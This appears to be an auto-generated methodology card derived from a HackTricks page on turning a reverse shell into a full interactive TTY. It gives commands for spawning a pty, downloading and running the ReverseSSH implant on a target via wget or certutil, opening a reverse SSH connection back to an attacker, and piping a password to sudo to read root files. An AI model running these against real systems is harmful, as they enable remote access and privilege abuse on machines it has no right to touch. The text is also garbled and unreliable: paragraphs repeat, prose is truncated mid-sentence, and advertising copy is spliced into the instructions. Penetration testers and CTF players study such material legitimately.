# Full TTYs

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1296094B863D72B6`
> Repository: shishirsub10/hacktricks
> Original path: generic-methodologies-and-resources/shells/full-ttys.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/generic-methodologies-and-resources/shells/full-ttys.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Note that the shell you set in the SHELL variable must be listed inside _/etc/shells_ or The value for the SHELL variable was not found in the /etc/shells file This incident has been reported. Also, note that the next snippets only work in bash. If you're in a zsh, change to a bash before obtaining the shell by running bash.

## Concept

Note that the shell you set in the SHELL variable must be listed inside _/etc/shells_ or The value for the SHELL variable was not found in the /etc/shells file This incident has been reported. Also, note that the next snippets only work in bash. If you're in a zsh, change to a bash before obtaining the shell by running bash.

## Objective

Reproduce the documented solution for Full TTYs and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Python
- script
- ReverseSSH
- ReverseSSH (command 2)

## Tools

nmap, wget, netcat, socat, python, file

## Phases

### analysis: Python

{% code overflow="wrap" %} {% hint style="info" %} You can get the number of rows and columns executing stty -a {% endhint %}

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'

(inside the nc session) CTRL+Z;stty raw -echo; fg; ls; export SHELL=/bin/bash; export TERM=screen; stty rows 38 columns 116; reset;
```

### analysis: script

{% code overflow="wrap" %}

```bash
script /dev/null -qc /bin/bash #/dev/null is to not store anything
(inside the nc session) CTRL+Z;stty raw -echo; fg; ls; export SHELL=/bin/bash; export TERM=screen; stty rows 38 columns 116; reset;
```

### analysis: ReverseSSH

A convenient way for interactive shell access, as well as file transfers and port forwarding, is dropping the statically-linked ssh server ReverseSSH onto the target. Below is an example for x86 with upx-compressed binaries. For other binaries, check releases page. 1. Prepare locally to catch the ssh port forwarding request: {% code overflow="wrap" %} (2a) Linux target: {% code overflow="wrap" %} (2b) Windows 10 target (for earlier versions, check project readme): {% code overflow="wrap" %} If t

```bash
# Drop it via your preferred way, e.g.
wget -q https://github.com/Fahrj/reverse-ssh/releases/latest/download/upx_reverse-sshx86 -O /dev/shm/reverse-ssh && chmod +x /dev/shm/reverse-ssh

/dev/shm/reverse-ssh -v -l -p 4444
```

### analysis: ReverseSSH (command 2)

A convenient way for interactive shell access, as well as file transfers and port forwarding, is dropping the statically-linked ssh server ReverseSSH onto the target. Below is an example for x86 with upx-compressed binaries. For other binaries, check releases page. 1. Prepare locally to catch the ssh port forwarding request: {% code overflow="wrap" %} (2a) Linux target: {% code overflow="wrap" %} (2b) Windows 10 target (for earlier versions, check project readme): {% code overflow="wrap" %} If t

```bash
# Drop it via your preferred way, e.g.
wget -q https://github.com/Fahrj/reverse-ssh/releases/latest/download/upx_reverse-sshx86 -O /dev/shm/reverse-ssh && chmod +x /dev/shm/reverse-ssh

/dev/shm/reverse-ssh -p 4444 kali@{target_ip}
```

### analysis: ReverseSSH (command 3)

A convenient way for interactive shell access, as well as file transfers and port forwarding, is dropping the statically-linked ssh server ReverseSSH onto the target. Below is an example for x86 with upx-compressed binaries. For other binaries, check releases page. 1. Prepare locally to catch the ssh port forwarding request: {% code overflow="wrap" %} (2a) Linux target: {% code overflow="wrap" %} (2b) Windows 10 target (for earlier versions, check project readme): {% code overflow="wrap" %} If t

```bash
# Drop it via your preferred way, e.g.
certutil.exe -f -urlcache https://github.com/Fahrj/reverse-ssh/releases/latest/download/upx_reverse-sshx86.exe reverse-ssh.exe

reverse-ssh.exe -p 4444 kali@{target_ip}
```

### analysis: No TTY

If for some reason you cannot obtain a full TTY you still can interact with programs that expect user input. In the following example, the password is passed to sudo to read a file: Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of

```bash
expect -c 'spawn sudo -S cat "/root/root.txt";expect "*password*";send "";send "\r\n";interact'
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `generic-methodologies-and-resources/shells/full-ttys.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/generic-methodologies-and-resources/shells/full-ttys.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
